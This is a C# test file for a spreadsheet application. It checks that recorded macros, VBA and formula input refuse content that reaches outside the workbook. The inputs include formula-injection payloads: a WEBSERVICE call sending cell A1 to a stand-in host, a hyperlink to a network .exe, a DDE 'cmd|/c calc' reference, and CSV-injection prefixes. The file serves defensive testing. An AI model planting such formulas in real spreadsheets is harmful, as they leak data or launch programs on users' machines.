// SPDX-FileCopyrightText: 2026 Mátrix contributors
// SPDX-License-Identifier: GPL-3.0-or-later
using System.Diagnostics;
using Matrix.Sheets.Editing;
using Matrix.Sheets.Files;
using Matrix.Sheets.Macros;
using Matrix.Sheets.Model;
using Matrix.Sheets.Vba;
using Matrix.Sheets.Vba.Run;
using Xunit;
using Module = Matrix.Tests.VbaSample.Module;

namespace Matrix.Tests;

/// <summary>What the review at the end of the work has found about macros and recordings: they stay inside the workbook, and what they ask for has its limits.</summary>
public class FinalReviewMacroTests
{
    private static Area R(string a1) => Calc.Range(a1);

    // ---- What gets into the cells ----

    private static readonly (string Name, Action<Calc> Act)[] Reaching =
    [
        ("a web address", c => c["B1"] = "=WEBSZOLGÁLTATÁS(\"http://pelda.invalid/?\"&A1)"),
        ("with a plus", c => c["B1"] = "+WEBSZOLGÁLTATÁS(\"http://pelda.invalid/?\"&A1)"),
        ("a link", c => c["B1"] = "=HIPERHIVATKOZÁS(\"\\\\pelda\\x.exe\";\"Megnyitás\")"),
        ("a link in many cells", c => c.Ed.SetInputs(c.S, [R("B1:C4")], new CellPos(0, 1), "=HIPERHIVATKOZÁS(\"http://pelda.invalid\")")),
        ("another workbook", c => c["B1"] = "='\\\\pelda\\share\\[b.xlsx]S'!A1"),
        ("a name in another workbook", c => c["B1"] = "=[b.xlsx]S!nev"),
        ("a rule", c => c.Ed.AddRule(c.S, [R("A1:A3")], new RuleDraft(RuleKind.Formula) { First = "=WEBSZOLGÁLTATÁS(\"http://pelda.invalid/?\"&A1)=1", Look = new StyleChange { Bold = true } })),
        ("a check", c => c.Ed.SetCheck(c.S, null, [R("A1:A3")], new CheckDraft(CheckKind.Formula) { First = "=WEBSZOLGÁLTATÁS(\"http://pelda.invalid/?\"&A1)=1" })),
    ];

    public static TheoryData<string> ReachingNames => [.. Reaching.Select(r => r.Name)];

    /// <summary>The question before it promises that a recording reaches no other file, program or address. So it may not leave anything behind that does.</summary>
    [Theory]
    [MemberData(nameof(ReachingNames))]
    public void ARecordingPutsInNothingThatReachesOut(string name)
    {
        var act = Reaching.First(r => r.Name == name).Act;
        Recording recording;
        try
        {
            recording = MacroTests.Record(new Calc("hu-HU").Fill("A1", "1/2/3"), () => act(new Calc("hu-HU")));
        }
        catch (Exception)
        {
            recording = null!;
        }
        // It is recorded where it is done.
        var from = new Calc("hu-HU").Fill("A1", "1/2/3");
        try
        {
            recording = MacroTests.Record(from, () => act(from));
        }
        catch (EditRefusedException)
        {
            // Not even by hand.
            return;
        }
        var c = new Calc("hu-HU").Fill("A1", "1/2/3");
        var before = Calc.State(c.Book);
        var stopped = Assert.Throws<PlayStoppedException>(() => MacroTests.Play(c, recording));
        Assert.Equal("refused.outside", Assert.IsType<EditRefusedException>(stopped.InnerException).Key);
        Assert.Equal(before, Calc.State(c.Book));
        // The user may go on doing it by hand.
        act(c);
        Assert.NotEqual(before, Calc.State(c.Book));
    }

    [Fact]
    public void APuzzleOfTextsDoesNotBecomeAFormulaThatReachesOut()
    {
        var from = new Calc("hu-HU");
        var recording = MacroTests.Record(from, () =>
        {
            from["A1"] = "xWEBSZOLGÁLTATÁS(\"http://pelda.invalid\")";
            from.Ed.ReplaceAll(from.S, new FindOptions("xW") { MatchCase = true }, "=W");
        });
        Assert.StartsWith("=WEB", from.Formula("A1"));
        var c = new Calc("hu-HU");
        try
        {
            MacroTests.Play(c, recording);
        }
        catch (PlayStoppedException)
        {
        }
        Assert.DoesNotContain(c.S.Cells.In(Area.Whole), x => x.Cell.Formula is not null);
    }

    [Fact]
    public void ARecordingInAMacroMakesNoLink()
    {
        var from = new Calc("hu-HU");
        var recording = MacroTests.Record(from, () => from.Ed.SetLink(from.S, new CellPos(0, 0), LinkTarget.From("https://example.org/a")!, "Oldal")) with { Name = "Hivatkozó" };
        var c = new Calc("hu-HU");
        c.Ed.KeepRecording(recording, c.S);
        var before = Calc.State(c.Book);
        Assert.Throws<MacroStoppedException>(() => MacroLanguageTests.Run(c, "lejátszd \"Hivatkozó\""));
        Assert.Equal(before, Calc.State(c.Book));
        // Played by itself it does what the user has recorded.
        MacroTests.Play(c, recording);
        Assert.Single(c.S.Links.All);
    }

    /// <summary>The formula is written down in the language of the workbook and read again: what gets into the cell is looked at, not only what was meant.</summary>
    [Theory]
    [InlineData("=LET(HIPERHIVATKOZAS,1,HIPERHIVATKOZAS(\"\"\\\\pelda\\x.exe\"\",\"\"Nyisd\"\"))")]
    [InlineData("=LET(IMPORTCSV,1,1)+IMPORTCSV(\"\"http://pelda.invalid\"\")")]
    [InlineData("=masik.xlsx!nev")]
    [InlineData("='\\\\pelda\\share\\b.xlsx'!nev")]
    [InlineData("='http://pelda.invalid/b.xlsx'!nev")]
    [InlineData("='cmd|/c calc'!A1")]
    [InlineData("=Nincsilyen!A1")]
    [InlineData("=SUM(Munka1:Nincsilyen!A1)")]
    [InlineData("=[1]!Fn(A1)")]
    [InlineData("='[b.xlsx]S'!Fn(A1)")]
    public void NoWayOfWritingAFormulaLeadsOut(string formula)
    {
        foreach (var language in new[] { "hu-HU", "en-US" })
        {
            var c = new Calc(language).Fill("A1", "1");
            var before = Calc.State(c.Book);
            var text = formula.Replace("Munka1", c.S.Name);
            Assert.ThrowsAny<Exception>(() => VbaTry.Do(c, $"Range(\"B1\").Formula = \"{text}\""));
            Assert.Equal(before, Calc.State(c.Book));
            if (!text.Contains('\\') || !text.StartsWith("='", StringComparison.Ordinal))
            {
                Assert.ThrowsAny<Exception>(() => MacroLanguageTests.Run(c, "formula B1 = " + text[1..].Replace("\"\"", "\""), "en"));
                Assert.Equal(before, Calc.State(c.Book));
            }
        }
    }

    [Fact]
    public void ANameOfTheWorkbookDoesNotBecomeAFunctionThatReachesOut()
    {
        var c = new Calc("hu-HU").Fill("A1", "1");
        var before = Calc.State(c.Book);
        Assert.ThrowsAny<Exception>(() => VbaTry.Do(c, "Range(\"Z1\").Name = \"HIPERHIVATKOZAS\"\nRange(\"B1\").Formula = \"=HIPERHIVATKOZAS(\"\"http://pelda.invalid\"\",\"\"x\"\")\""));
        Assert.Equal(before, Calc.State(c.Book));
    }

    [Fact]
    public void WhatIsHarmlessStillWorks()
    {
        var c = new Calc("hu-HU").Fill("A1", "3/4");
        VbaTry.Do(c, "Range(\"B1\").Formula = \"=LET(x,A1,f,LAMBDA(y,y*2),f(x)+1)\"\nWorksheets.Add.Name = \"Új\"\nWorksheets(\"" + c.S.Name + "\").Range(\"B2\").Formula = \"=SUM(Új!A1:A3)+A2\"");
        Assert.Equal(("7", "4"), (Calc.Text(c.Book.FindSheet("Munka1")!.ValueAt(0, 1)), Calc.Text(c.Book.FindSheet("Munka1")!.ValueAt(1, 1))));
        MacroLanguageTests.Run(c, "képlet C1 = LET(x; Munka1!A1; duplaz; LAMBDA(y; y*2); duplaz(x))");
    }

    /// <summary>A text that looks like a formula is one only for somebody who opens the cell in Excel and leaves it with Enter.</summary>
    [Theory]
    [InlineData("Range(\"A1\").Value = \"'=WEBSERVICE(\"\"http://pelda.invalid\"\")\"")]
    [InlineData("Range(\"A1\").Value = \"'+A2+1\"")]
    [InlineData("Range(\"A1\").Value = \"'-A2-1\"")]
    [InlineData("Range(\"A1\").Value = \"'@SUM(A2)\"")]
    public void ATextThatLooksLikeAFormulaIsMarkedAsAText(string line)
    {
        var c = new Calc();
        VbaTry.Do(c, line);
        var cell = c.S.Cells.Get(0, 0)!;
        Assert.True(cell.Constant.IsText);
        Assert.True(c.Book.Styles[cell.Style].QuotePrefix);
        c["A1"] = c.Formula("A1");
        Assert.True(c.S.Cells.Get(0, 0)!.Constant.IsText);
    }

    // ---- How much it may take ----

    [Fact]
    public void ARecordingHasItsLimits()
    {
        foreach (var act in new Action<Calc>[] { c => c.Ed.Merge(c.S, R("A1:XFC1048576"), true), c => c.Ed.SetBorders(c.S, [R("A1:XFC1048575")], BorderKind.All) })
        {
            var c = new Calc();
            Assert.Equal("refused.tooMany", Assert.Throws<EditRefusedException>(() => act(c)).Key);
        }
        var from = new Calc();
        var recording = MacroTests.Record(from, () => from["A1"] = "=SUM(SEQUENCE(3000,3000)*SEQUENCE(3000,3000))");
        var d = new Calc();
        var player = new Player(d.Ed, recording, d.S, default) { StepTime = TimeSpan.FromMilliseconds(20) };
        Assert.IsType<Sheets.Formulas.WorkStoppedException>(Assert.Throws<PlayStoppedException>(() => player.PlayAll()).InnerException);
        Assert.True(d.S.IsEmpty);
        d["A1"] = "=1+1";
        Assert.Equal("2", d["A1"]);
    }

    [Trait("Category", "Speed")]
    [Collection(nameof(SpeedTests))]
    public class Speed
    {
        [Fact]
        public void ReplacingByAHugeTextTakesNothing()
        {
            var c = new Calc();
            var clock = Stopwatch.StartNew();
            VbaTry.Do(c, "Range(\"A1:A2000\").Value = String(50, \"a\")\nRange(\"A1:A2000\").Replace \"a\", String(20000000, \"b\")\nRange(\"B1\").Value = Len(Range(\"A1\").Value)");
            Assert.Equal("50", c["B1"]);
            Assert.True(clock.Elapsed.TotalSeconds < 5, "took " + clock.Elapsed);
        }

        [Fact]
        public void ThousandsOfConstantsAndNamesAreFoundQuickly()
        {
            var clock = Stopwatch.StartNew();
            var constants = string.Concat(Enumerable.Range(0, 40_000).Select(i => $"Const k{i} = {i}\n"));
            var project = VbaTry.Project(constants + "Sub Proba()\nDim x\n" + string.Concat(Enumerable.Range(0, 1500).Select(i => $"x = k{i * 20}\nx = k{i * 20 + 1}\nx = k{39_999 - i}\n")) + "Range(\"A1\").Value = x\nEnd Sub");
            var c = new Calc();
            VbaTry.Run(c, project);
            Assert.True(clock.Elapsed.TotalSeconds < 6, "constants took " + clock.Elapsed);

            var d = new Calc("hu-HU");
            d.Book.History.Run("x", () => d.Book.SetNames([.. Enumerable.Range(0, 20_000).Select(i => DefinedNameOf("n" + i, i == 19_999 ? "1" : "n" + (i + 1)))]));
            clock.Restart();
            var text = string.Concat(Enumerable.Repeat("A1 = 1 + n0\n", 2000));
            Assert.NotNull(MacroLanguageTests.Read(d, text));
            Assert.True(clock.Elapsed.TotalSeconds < 6, "names took " + clock.Elapsed);
        }

        private static DefinedName DefinedNameOf(string name, string text)
        {
            var c = new Calc();
            c.Ed.DefineName(name.Replace("n", "név"), c.S, Calc.Range("A1"));
            Sheets.Formulas.Parser.TryParse(text, Sheets.Formulas.FormulaSyntax.InFile, 0, 0, out var tree);
            return c.Book.Names[0] with { Name = name, Text = text, Tree = tree, Scope = null };
        }
    }
}
